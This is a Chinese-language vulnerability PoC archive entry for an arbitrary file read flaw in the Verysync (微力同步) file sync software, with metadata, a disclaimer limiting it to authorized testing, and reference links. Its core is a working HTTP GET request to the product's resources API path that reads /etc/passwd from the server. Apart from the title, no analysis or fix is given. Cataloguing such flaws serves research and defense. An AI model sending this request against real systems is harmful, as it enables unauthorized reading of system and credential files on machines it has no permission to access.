---
title: 微力同步Verysync resources 任意文件读取漏洞
cve: ''
severity: 高危
type: 任意文件或目录访问
vendor: ''
product: 微力同步
published: '2026-01-07'
poc: Public
language: http
source: https://vip.vulbox.com/detail/2008732141172690944
biupoc_url: https://poc.biu.life/ti/PTPTWaOCmbTO3Xjk6VLa5vBjO-Grd52nTBLNQMdwB0_BXlMdLTKlY2XtY8lkOxWR2y6K5kJabd2TedeuTSS3yNI0tCn-CCk79cSOk901pbY9mg
references:
- https://blog.csdn.net/m0_50125527/article/details/156446876
- https://vuldb.com/?id.334617
- https://attackerkb.com/topics/5PsTi9108s/cve-2025-14197
- https://app.opencve.io/cve/?product=verysync&vendor=verysync
- https://vuldb.com/?submit.699537
- https://github.com/advisories/GHSA-wghp-x8f8-p2w5
- https://cve.imfht.com/detail/CVE-2025-14197
---

# 微力同步Verysync resources 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/PTPTWaOCmbTO3Xjk6VLa5vBjO-Grd52nTBLNQMdwB0_BXlMdLTKlY2XtY8lkOxWR2y6K5kJabd2TedeuTSS3yNI0tCn-CCk79cSOk901pbY9mg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：任意文件或目录访问
- **影响产品**：微力同步
- **收录日期**：2026-01-07
- **PoC 状态**：Public

## 描述

微力同步Verysync resources 任意文件读取漏洞

## PoC

```http
GET /rest/f/api/resources/f96956469e7be39d/etc/passwd?override=false HTTP/1.1
Host:
```

独立文件：[`pocs/2026/2026_微力同步verysync-resources-任意文件读取漏洞.http`](../../pocs/2026/2026_微力同步verysync-resources-任意文件读取漏洞.http)


## 参考链接

- 来源：https://vip.vulbox.com/detail/2008732141172690944
- https://blog.csdn.net/m0_50125527/article/details/156446876
- https://vuldb.com/?id.334617
- https://attackerkb.com/topics/5PsTi9108s/cve-2025-14197
- https://app.opencve.io/cve/?product=verysync&vendor=verysync
- https://vuldb.com/?submit.699537
- https://github.com/advisories/GHSA-wghp-x8f8-p2w5
- https://cve.imfht.com/detail/CVE-2025-14197
